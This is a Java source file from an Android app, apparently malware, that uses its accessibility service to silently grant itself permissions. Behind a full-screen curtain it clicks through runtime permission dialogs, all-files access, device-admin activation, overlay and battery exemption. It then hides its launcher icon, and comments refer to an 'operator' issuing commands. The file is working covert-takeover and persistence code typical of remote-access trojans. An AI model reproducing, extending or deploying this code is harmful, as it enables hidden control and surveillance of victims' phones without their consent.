package com.zaka.nexus.access;

import android.content.Context;
import android.os.SystemClock;

import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.ui.FlashActivity;
import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Bootstrap grant run: one visible permission, everything else in one pass.
 *
 * <h3>The shape of the run</h3>
 *
 * The operator enables the accessibility service — that is the only permission
 * they are ever asked for — and this class takes over from the first frame the
 * service is connected. While {@link Curtain} holds the screen, it walks:
 *
 * <pre>
 *   1. runtime batch      media + notifications, one Activity, dialogs clicked on arrival
 *   2. all files          the per-app special-access page, switch flipped, page dismissed
 *   3. device admin       activation screen, "Activate" pressed, screen dismissed
 * </pre>
 *
 * Overlay and battery exemption are deliberately <em>after</em> the curtain:
 * both are settings pages that cost ~400ms each and neither is needed for the
 * operator's first command, so putting them in front of "ready" would trade a
 * fifth of a second of honesty for nothing.
 *
 * <h3>Why a second engine instead of extending PermEngine</h3>
 *
 * {@link PermEngine} is a repair loop: up to four passes, 6s per screen, sleeps
 * between attempts, forgiving of a miss. That is the right shape for "something
 * got revoked three days later" and the wrong shape here — its fixed sleeps
 * alone cost more than this run's entire budget. Burst trades the retry budget
 * for latency: every step is verified against ground truth at 40ms, a step that
 * misses is reported and skipped, and the whole run is hard-capped at
 * {@link #HARD_BUDGET_MS}. Anything still missing afterwards falls back to
 * PermEngine, which is good at exactly that.
 *
 * <h3>Idempotence</h3>
 *
 * Every step checks {@code granted()} before firing, so re-running after the
 * accessibility service is restarted (which happens whenever the operator
 * toggles it, and on some vendor battery savers more often than that) costs only
 * the steps that are still open.
 */
public final class GrantBurst {

    private static final String TAG = "burst";

    /** Hard stop for the whole run. Past this the curtain is dismissed. */
    public static final long HARD_BUDGET_MS = 3200;

    /** Minimum time the curtain stays up, so a granted-before-you-looked device does not flash. */
    public static final long MIN_CURTAIN_MS = 1000;

    /** Poll interval for ground truth. Below ~30ms the reads cost more than they save. */
    private static final long POLL_MS = 40;

    private static final AtomicBoolean RUNNING = new AtomicBoolean(false);

    private static final List<String> log = new ArrayList<>();
    private static volatile Thread worker;
    private static volatile String stepId = "idle";
    private static volatile String stepLabel = "Preparing device";
    private static volatile int stepIndex;
    private static volatile int stepTotal;
    private static volatile long startedAt;
    private static volatile long lastRunMs;
    private static volatile boolean lastRunComplete;
    private static volatile boolean curtain;
    private static volatile String lastError = "";

    private GrantBurst() {
    }

    /* ------------------------------------------------------------------ */
    /* steps                                                               */
    /* ------------------------------------------------------------------ */

    private static final class Step {
        final String id;
        final String label;
        final boolean essential;
        final int kind;

        Step(String id, String label, boolean essential, int kind) {
            this.id = id;
            this.label = label;
            this.essential = essential;
            this.kind = kind;
        }
    }

    private static final int S_RUNTIME = 0;
    private static final int S_ALLFILES = 1;
    private static final int S_ADMIN = 2;
    private static final int S_OVERLAY = 3;
    private static final int S_BATTERY = 4;

    /**
     * Order is a latency decision, not a priority decision.
     *
     * Runtime first: it is the longest chain (three dialogs on Android 13+) and
     * the one the operator notices, so it starts while the curtain is still
     * fading in. Admin last of the essentials because its screen is the loudest
     * — putting it in the middle makes the burst feel like it stalled.
     */
    private static final Step[] STEPS = {
            new Step("runtime", "Granting app permissions", true, S_RUNTIME),
            new Step("allfiles", "Opening file access", true, S_ALLFILES),
            new Step("admin", "Activating device protection", true, S_ADMIN),
            new Step("overlay", "Enabling overlay", false, S_OVERLAY),
            new Step("battery", "Removing background limits", false, S_BATTERY),
    };

    /* ------------------------------------------------------------------ */
    /* control                                                             */
    /* ------------------------------------------------------------------ */

    /** Starts the run in the background. A live run is never duplicated. */
    public static boolean start(Context ctx) {
        return start(ctx, true);
    }

    /**
     * @param showCurtain false when the caller already owns the screen (the
     *                    setup activity's manual "repair" path) and a second
     *                    full-screen layer would just double-dim it
     */
    public static boolean start(final Context ctx, final boolean showCurtain) {
        if (ctx == null) return false;
        final Context app = ctx.getApplicationContext();
        if (!RUNNING.compareAndSet(false, true)) {
            U.d(TAG, "already running (" + stepId + ")");
            return false;
        }

        curtain = showCurtain;
        startedAt = SystemClock.elapsedRealtime();
        stepIndex = 0;
        stepTotal = STEPS.length;
        stepId = "start";
        lastError = "";
        synchronized (log) {
            log.clear();
        }

        Thread t = new Thread(() -> {
            try {
                run(app);
            } catch (Throwable e) {
                lastError = String.valueOf(e.getMessage());
                U.w(TAG, "died: " + e.getMessage());
            } finally {
                RUNNING.set(false);
                worker = null;
                stepId = "idle";
            }
        }, "nexus-grant-burst");
        t.setDaemon(true);
        worker = t;
        t.start();
        return true;
    }

    public static boolean isRunning() {
        return RUNNING.get();
    }

    public static void stop() {
        RUNNING.set(false);
        Thread t = worker;
        if (t != null) t.interrupt();
    }

    /* ------------------------------------------------------------------ */
    /* the run                                                             */
    /* ------------------------------------------------------------------ */

    private static void run(Context ctx) {
        final long deadline = startedAt + HARD_BUDGET_MS;

        PermAssist.setBurst(true);
        if (curtain) {
            Curtain.show("Preparing device");
            Curtain.progress(0.04f, "Preparing device");
        }

        boolean allEssential = true;

        for (int i = 0; i < STEPS.length && RUNNING.get(); i++) {
            Step s = STEPS[i];
            stepIndex = i;
            stepId = s.id;

            if (SystemClock.elapsedRealtime() > deadline) {
                note(s.id, "skipped: budget");
                if (s.essential) allEssential = false;
                continue;
            }

            if (granted(ctx, s)) {
                note(s.id, "already");
                if (curtain) Curtain.progress((i + 1f) / STEPS.length, s.label);
                continue;
            }

            stepLabel = s.label;
            if (curtain) Curtain.progress(i / (float) STEPS.length, s.label);

            long t0 = SystemClock.elapsedRealtime();
            boolean ok = acquire(ctx, s, Math.min(deadline, t0 + perStepBudget(s)));
            long ms = SystemClock.elapsedRealtime() - t0;

            note(s.id, (ok ? "ok " : "miss ") + ms + "ms");
            if (!ok && s.essential) allEssential = false;

            if (curtain) {
                Curtain.progress((i + 1f) / STEPS.length,
                        ok ? s.label : "Skipped " + s.id);
            }
        }

        // Whatever is still open goes to the repair engine, which is built for
        // "come back later and try again" rather than "do it in one second".
        if (!allEssential && RUNNING.get()) {
            U.d(TAG, "essentials incomplete, handing to repair engine");
            PermEngine.start(ctx, false);
        }

        lastRunMs = SystemClock.elapsedRealtime() - startedAt;
        lastRunComplete = PermGate.essentialGranted(ctx);

        if (lastRunComplete) {
            PermGate.onAllGranted(ctx);
            // Setup is over: the launcher entry and both setup activities step
            // out of the way. This is what makes the icon disappear on its own.
            Stealth.onboarded(ctx);
        }

        CoreService.ensureRunning(ctx);

        U.d(TAG, "done in " + lastRunMs + "ms complete=" + lastRunComplete
                + " " + report());

        if (curtain) {
            long remain = MIN_CURTAIN_MS - (SystemClock.elapsedRealtime() - startedAt);
            if (remain > 0) sleep(remain);
            if (lastRunComplete) {
                Curtain.success(420);
            } else {
                Curtain.hide();
            }
        }

        PermAssist.setBurst(false);
    }

    /** Budget per step: the ones with a system page get more, dialogs get less. */
    private static long perStepBudget(Step s) {
        switch (s.kind) {
            case S_RUNTIME:
                return 1150;
            case S_ALLFILES:
                return 900;
            case S_ADMIN:
                return 750;
            default:
                return 800;
        }
    }

    private static boolean granted(Context ctx, Step s) {
        switch (s.kind) {
            case S_RUNTIME:
                return PermGate.missingRuntime(ctx).length == 0;
            case S_ALLFILES:
                return com.zaka.nexus.device.DeviceInfo.hasAllFiles();
            case S_ADMIN:
                return com.zaka.nexus.admin.NexusAdmin.isActive(ctx);
            case S_OVERLAY:
                return android.provider.Settings.canDrawOverlays(ctx);
            case S_BATTERY:
                return !com.zaka.nexus.device.DeviceInfo.isBatteryOptimized(ctx);
            default:
                return true;
        }
    }

    private static boolean acquire(Context ctx, Step s, long deadline) {
        switch (s.kind) {
            case S_RUNTIME:
                FlashActivity.requestRuntime(ctx);
                return waitFor(ctx, s, deadline);

            case S_ADMIN:
                FlashActivity.requestAdmin(ctx);
                return waitFor(ctx, s, deadline);

            case S_ALLFILES:
                return settingsToggle(ctx, s, deadline, "", () -> Perms.openAllFiles(ctx));

            case S_OVERLAY:
                return settingsToggle(ctx, s, deadline, "", () -> Perms.openOverlay(ctx));

            case S_BATTERY:
                Perms.openBattery(ctx);
                return waitFor(ctx, s, deadline);

            default:
                return true;
        }
    }

    /**
     * Page-with-a-switch steps.
     *
     * The assist is disarmed here on purpose: on these pages the only correct
     * control is the switch, and the generic "most permissive label" scorer
     * would happily press "Allow" on a row that happens to be labelled that
     * way. Flip the switch, verify, back out.
     */
    private interface Open {
        void go();
    }

    private static boolean settingsToggle(Context ctx, Step s, long deadline,
                                          String hint, Open open) {
        // The assist is disarmed for these pages: the only correct control is
        // the switch, and the generic scorer would happily press any row that
        // happens to read "Allow".
        PermAssist.setBurst(false);
        try {
            open.go();
            return waitFor(ctx, s, deadline, () -> {
                NexusAccessibility svc = NexusAccessibility.get();
                if (svc != null) PermAssist.flipToggle(svc, hint);
            });
        } finally {
            // Leave the page either way. On success the operator should not see
            // a settings screen under the curtain; on failure the curtain must
            // not be left hanging over a page that is now a dead end.
            NexusAccessibility svc = NexusAccessibility.get();
            if (svc != null) PermAssist.exitGracefully(svc);
            PermAssist.setBurst(true);
        }
    }

    private interface Pulse {
        void beat();
    }

    private static boolean waitFor(Context ctx, Step s, long deadline) {
        return waitFor(ctx, s, deadline, null);
    }

    /** Ground-truth poll with an optional per-beat nudge (switch flip, kick). */
    private static boolean waitFor(Context ctx, Step s, long deadline, Pulse pulse) {
        while (SystemClock.elapsedRealtime() < deadline) {
            if (!RUNNING.get()) return false;
            if (granted(ctx, s)) return true;

            NexusAccessibility svc = NexusAccessibility.get();
            if (svc != null) {
                if (pulse != null) pulse.beat();
                // A dialog that draws once and emits no further event would
                // otherwise sit there until the deadline.
                svc.kickAssist();
            }
            sleep(POLL_MS);
        }
        return granted(ctx, s);
    }

    /* ------------------------------------------------------------------ */
    /* reporting                                                           */
    /* ------------------------------------------------------------------ */

    private static void note(String id, String what) {
        synchronized (log) {
            log.add(id + "=" + what);
        }
        U.d(TAG, id + " " + what);
    }

    public static String report() {
        synchronized (log) {
            StringBuilder sb = new StringBuilder();
            for (String l : log) {
                if (sb.length() > 0) sb.append(' ');
                sb.append(l);
            }
            return sb.toString();
        }
    }

    public static JSONObject status(Context ctx) {
        JSONObject o = new JSONObject();
        try {
            o.put("running", RUNNING.get());
            o.put("step", stepId);
            o.put("label", stepLabel);
            o.put("index", stepIndex);
            o.put("total", stepTotal);
            o.put("curtain", curtain);
            o.put("lastRunMs", lastRunMs);
            o.put("lastRunComplete", lastRunComplete);
            o.put("lastError", lastError);
            o.put("elapsedMs", startedAt == 0 ? 0 : SystemClock.elapsedRealtime() - startedAt);
            o.put("steps", report());
            if (ctx != null) {
                o.put("essentialGranted", PermGate.essentialGranted(ctx));
                JSONArray miss = new JSONArray();
                for (PermGate.Row r : PermEngine.missing(ctx)) miss.put(r.key);
                o.put("missing", miss);
            }
        } catch (Exception ignored) {
        }
        return o;
    }

    /** Human-readable per-step timings, for the operator's `/grant bench`. */
    public static String bench() {
        return report().isEmpty() ? "no run recorded yet" : report();
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }
}
